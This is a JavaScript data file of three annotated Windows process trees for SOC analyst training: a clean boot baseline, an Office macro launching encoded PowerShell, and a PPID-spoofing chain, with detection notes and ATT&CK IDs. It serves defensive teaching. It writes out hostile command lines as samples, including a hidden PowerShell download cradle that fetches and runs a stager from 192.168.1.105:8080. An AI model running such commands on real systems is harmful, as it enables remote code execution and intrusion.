/**
 * Basework — Process Tree Data
 * Three pre-built example trees for SOC analyst training.
 *
 * Node schema:
 *   id         string   unique node identifier
 *   name       string   display name (process name + key args)
 *   pid        number   illustrative PID
 *   cmd        string   full command line (optional)
 *   status     'normal' | 'suspicious' | 'system'
 *   info       object   detail panel content
 *     expectedParent  string   what the legitimate parent should be
 *     note            string   analysis note
 *     attackId        string   ATT&CK technique ID (optional)
 *   children   array    child nodes
 */

const TREES = [
  {
    id: 'normal-boot',
    title: 'Normal Windows Boot / Logon Tree',
    description: 'Expected process ancestry on a clean Windows 10/11 or Server 2022 system after user logon. Use as baseline for anomaly detection.',
    root: {
      id: 'n-system',
      name: 'System',
      pid: 4,
      status: 'system',
      info: {
        expectedParent: 'None (kernel process)',
        note: 'Kernel-mode process. Always PID 4. Not a user-mode executable. Direct child of nothing — it is the root of the Windows process tree. Spawns smss.exe at boot.'
      },
      children: [
        {
          id: 'n-smss',
          name: 'smss.exe',
          pid: 348,
          cmd: '%SystemRoot%\\System32\\smss.exe',
          status: 'normal',
          info: {
            expectedParent: 'System (PID 4)',
            note: 'Session Manager Subsystem. Exactly one primary instance, always a direct child of System (PID 4). Spawns per-session copies of itself to initialize each session; those copies self-terminate after handing off csrss.exe and wininit.exe/winlogon.exe. Running from anywhere other than System32, or with a parent other than PID 4, is a red flag.'
          },
          children: [
            {
              id: 'n-csrss0',
              name: 'csrss.exe  [Session 0]',
              pid: 512,
              cmd: '%SystemRoot%\\system32\\csrss.exe ObjectDirectory=\\Windows SharedSection=1024,20480,768 Windows=On SubSystemType=Windows ServerDll=basesrv,1 ...',
              status: 'normal',
              info: {
                expectedParent: 'smss.exe',
                note: 'Client/Server Runtime Subsystem for Session 0 (system session). One instance per session. Must be a child of smss.exe — any other parent is a masquerading indicator (T1036). Critical system process; cannot be terminated without BSOD.'
              },
              children: []
            },
            {
              id: 'n-wininit',
              name: 'wininit.exe',
              pid: 596,
              cmd: 'wininit.exe',
              status: 'normal',
              info: {
                expectedParent: 'smss.exe',
                note: 'Windows Initialization Process. Exactly one instance in Session 0. Parent of services.exe, lsass.exe, and (when Credential Guard is active) lsaiso.exe. Must be a child of smss.exe.'
              },
              children: [
                {
                  id: 'n-services',
                  name: 'services.exe',
                  pid: 680,
                  cmd: '%SystemRoot%\\system32\\services.exe',
                  status: 'normal',
                  info: {
                    expectedParent: 'wininit.exe',
                    note: 'Service Control Manager (SCM). Exactly one instance. ALL legitimate svchost.exe instances must be direct children of this process. A svchost.exe with any other parent is a high-confidence masquerading or injection indicator.'
                  },
                  children: [
                    {
                      id: 'n-svchost1',
                      name: 'svchost.exe -k NetworkService',
                      pid: 876,
                      cmd: 'C:\\Windows\\system32\\svchost.exe -k NetworkService -p',
                      status: 'normal',
                      info: {
                        expectedParent: 'services.exe',
                        note: 'Service host for the NetworkService group. Legitimate svchost.exe always carries a -k <group> argument. No -k argument = red flag. Multiple svchost.exe instances are normal and expected.'
                      },
                      children: []
                    },
                    {
                      id: 'n-svchost2',
                      name: 'svchost.exe -k LocalSystemNetworkRestricted',
                      pid: 932,
                      cmd: 'C:\\Windows\\system32\\svchost.exe -k LocalSystemNetworkRestricted -p',
                      status: 'normal',
                      info: {
                        expectedParent: 'services.exe',
                        note: 'Service host for LocalSystemNetworkRestricted group. Normal instance. Common groups include: NetworkService, LocalService, LocalSystem, LocalSystemNetworkRestricted, netsvcs, DcomLaunch.'
                      },
                      children: []
                    },
                    {
                      id: 'n-spoolsv',
                      name: 'spoolsv.exe',
                      pid: 1108,
                      cmd: 'C:\\Windows\\System32\\spoolsv.exe',
                      status: 'normal',
                      info: {
                        expectedParent: 'services.exe',
                        note: 'Print Spooler service. Legitimate service launched by SCM. Known target for PrintNightmare (CVE-2021-1675) exploitation — unusual children or DLL loads from spoolsv.exe warrant inspection.'
                      },
                      children: []
                    }
                  ]
                },
                {
                  id: 'n-lsass',
                  name: 'lsass.exe',
                  pid: 688,
                  cmd: 'C:\\Windows\\system32\\lsass.exe',
                  status: 'normal',
                  info: {
                    expectedParent: 'wininit.exe',
                    note: 'Local Security Authority Subsystem. Exactly one legitimate instance. Handles authentication token generation and credential storage. Primary credential dumping target — monitor Sysmon Event ID 10 (ProcessAccess) for unexpected handles opened to lsass with PROCESS_VM_READ access. A second lsass.exe or one with a non-wininit.exe parent is masquerading (T1036).'
                  },
                  children: []
                }
              ]
            },
            {
              id: 'n-csrss1',
              name: 'csrss.exe  [Session 1]',
              pid: 604,
              status: 'normal',
              info: {
                expectedParent: 'smss.exe',
                note: 'Client/Server Runtime Subsystem for Session 1 (interactive user session). One per interactive session. Must be a child of smss.exe.'
              },
              children: []
            },
            {
              id: 'n-winlogon',
              name: 'winlogon.exe',
              pid: 612,
              cmd: 'winlogon.exe',
              status: 'normal',
              info: {
                expectedParent: 'smss.exe',
                note: 'Windows Logon Process. One per interactive user session. Manages secure attention sequence (Ctrl+Alt+Del), logon UI, and launches userinit.exe after successful authentication. Must be a child of smss.exe.'
              },
              children: [
                {
                  id: 'n-userinit',
                  name: 'userinit.exe',
                  pid: 1844,
                  cmd: 'C:\\Windows\\system32\\userinit.exe',
                  status: 'normal',
                  info: {
                    expectedParent: 'winlogon.exe',
                    note: 'Runs logon scripts, then launches the user shell (explorer.exe) and immediately exits. Short-lived: after it exits, explorer.exe appears parentless in most tools — this is normal because userinit.exe has already terminated. Malicious additions to the Winlogon\\Userinit registry value cause extra processes to spawn here.'
                  },
                  children: [
                    {
                      id: 'n-explorer',
                      name: 'explorer.exe',
                      pid: 1892,
                      cmd: 'C:\\Windows\\Explorer.EXE',
                      status: 'normal',
                      info: {
                        expectedParent: 'userinit.exe (appears parentless after userinit exits — normal)',
                        note: 'Windows Shell. Parent of all user-launched processes. After userinit.exe exits, explorer.exe appears as a top-level process in most tools — this is expected behavior. A second explorer.exe or one with an unexpected parent (not userinit.exe) warrants investigation.'
                      },
                      children: [
                        {
                          id: 'n-chrome',
                          name: 'chrome.exe',
                          pid: 3108,
                          cmd: '"C:\\Program Files\\Google\\Chrome\\Application\\chrome.exe"',
                          status: 'normal',
                          info: {
                            expectedParent: 'explorer.exe',
                            note: 'User-launched browser. Normal child of the shell. Browsers spawning cmd.exe, powershell.exe, or wscript.exe as direct children is not normal and warrants investigation.'
                          },
                          children: []
                        },
                        {
                          id: 'n-cmd-user',
                          name: 'cmd.exe',
                          pid: 4320,
                          cmd: '"C:\\Windows\\system32\\cmd.exe"',
                          status: 'normal',
                          info: {
                            expectedParent: 'explorer.exe',
                            note: 'User-opened terminal. Normal child of the shell when opened via Start menu or Run. Examine the command line and any children for suspicious activity.'
                          },
                          children: []
                        }
                      ]
                    }
                  ]
                }
              ]
            }
          ]
        }
      ]
    }
  },

  {
    id: 'office-macro',
    title: 'Office Macro → Shell Chain',
    description: 'Macro-enabled document opens a shell to execute an encoded PowerShell payload. Standard footprint of macro-based initial access. Escalate on the winword.exe → cmd.exe edge.',
    root: {
      id: 'm-explorer',
      name: 'explorer.exe',
      pid: 1892,
      status: 'normal',
      info: {
        expectedParent: 'userinit.exe (appears parentless after userinit exits)',
        note: 'User shell. Normal starting point for user activity.'
      },
      children: [
        {
          id: 'm-winword',
          name: 'WINWORD.EXE',
          pid: 5108,
          cmd: '"C:\\Program Files\\Microsoft Office\\root\\Office16\\WINWORD.EXE" /n "C:\\Users\\user\\Downloads\\invoice_Q4.docm"',
          status: 'normal',
          info: {
            expectedParent: 'explorer.exe',
            note: 'Microsoft Word, opened by double-clicking a .docm file (macro-enabled document). Parent is normal. The .docm extension is the first signal — macro-enabled documents should be reviewed before execution in a corporate environment. Word itself is not yet suspicious here.'
          },
          children: [
            {
              id: 'm-cmd',
              name: 'cmd.exe',
              pid: 5444,
              cmd: 'cmd.exe /c powershell.exe -w hidden -nop -NonInteractive -enc SQBFAFgAIA...',
              status: 'suspicious',
              info: {
                expectedParent: 'explorer.exe or a user-opened terminal (never WINWORD.EXE)',
                attackId: 'T1059.003',
                note: 'SUSPICIOUS: Word spawning cmd.exe has no legitimate use case. This is the standard first-stage footprint of a macro payload. The macro executes Shell() or WScript.Shell to open cmd.exe, which then runs PowerShell. This parent-child pair alone is sufficient grounds to escalate.'
              },
              children: [
                {
                  id: 'm-ps',
                  name: 'powershell.exe',
                  pid: 5512,
                  cmd: 'powershell.exe -w hidden -nop -NonInteractive -enc SQBFAFgAIAAoAE4AZQB3AC0ATwBiAGoAZQBjAHQAIABOAGUAdAAuAFcAZQBiAEMAbABpAGUAbgB0ACkALgBEAG8AdwBuAGwAbwBhAGQAUwB0AHIAaQBuAGcAKAAn...',
                  status: 'suspicious',
                  info: {
                    expectedParent: 'User terminal or automation system (not cmd.exe spawned by Word)',
                    attackId: 'T1059.001',
                    note: 'SUSPICIOUS: -w hidden suppresses the console window. -nop skips the PowerShell profile. -NonInteractive prevents interactive prompts. -enc indicates a base64-encoded command — decode and inspect the content. Sysmon Event ID 4104 (script block logging) captures the decoded script if enabled. The combination of all four flags from a non-administrative parent is a high-confidence malicious indicator.'
                  },
                  children: []
                }
              ]
            }
          ]
        }
      ]
    }
  },

  {
    id: 'ppid-spoofing',
    title: 'PPID Spoofing Example',
    description: 'A malicious process uses CreateProcess with PROC_THREAD_ATTRIBUTE_PARENT_PROCESS to claim explorer.exe as its parent, disguising itself as a user-launched process. The svchost.exe without -k and with a non-services.exe parent is the primary indicator.',
    root: {
      id: 'p-explorer',
      name: 'explorer.exe',
      pid: 1892,
      status: 'normal',
      info: {
        expectedParent: 'userinit.exe (appears parentless after userinit exits)',
        note: 'Legitimate user shell. The following child relationship is fabricated via PPID spoofing — svchost.exe was not actually spawned by this process.'
      },
      children: [
        {
          id: 'p-svchost-fake',
          name: 'svchost.exe  ⚠ NO -k ARG',
          pid: 6820,
          cmd: 'C:\\Windows\\System32\\svchost.exe',
          status: 'suspicious',
          info: {
            expectedParent: 'services.exe (ONLY — never explorer.exe)',
            attackId: 'T1134.004',
            note: 'SUSPICIOUS — PPID SPOOFED: This process claims explorer.exe (PID 1892) as its parent via the PROC_THREAD_ATTRIBUTE_PARENT_PROCESS API. svchost.exe is never legitimately spawned by explorer.exe — only by services.exe. Two compound indicators: (1) wrong parent; (2) no -k <group> argument — every legitimate svchost.exe carries one. Verification: check Sysmon Event ID 1 ParentProcessGuid — if the GUID does not match a recorded explorer.exe lifecycle event, the PPID is fabricated. Also check timestamp consistency: was this svchost created before or after explorer.exe started?'
          },
          children: [
            {
              id: 'p-ps-beacon',
              name: 'powershell.exe',
              pid: 7012,
              cmd: 'powershell.exe -w hidden -nop -c "IEX (New-Object Net.WebClient).DownloadString(\'http://192.168.1.105:8080/stager\')"',
              status: 'suspicious',
              info: {
                expectedParent: 'User terminal or automation framework (not a PPID-spoofed svchost.exe)',
                attackId: 'T1059.001',
                note: 'SUSPICIOUS: Child of a PPID-spoofed svchost.exe. IEX (Invoke-Expression) with a download cradle retrieves and executes a remote script. Destination 192.168.1.105:8080 is an internal IP on a non-standard port — possible C2 over HTTP or a staging server during lateral movement. The full chain (explorer → svchost without -k → PowerShell with IEX) is a compound indicator. Pivot to: Sysmon Event ID 3 (network connections from PID 7012), Event ID 22 (DNS queries), and file writes from this PID.'
              },
              children: []
            }
          ]
        }
      ]
    }
  }
];
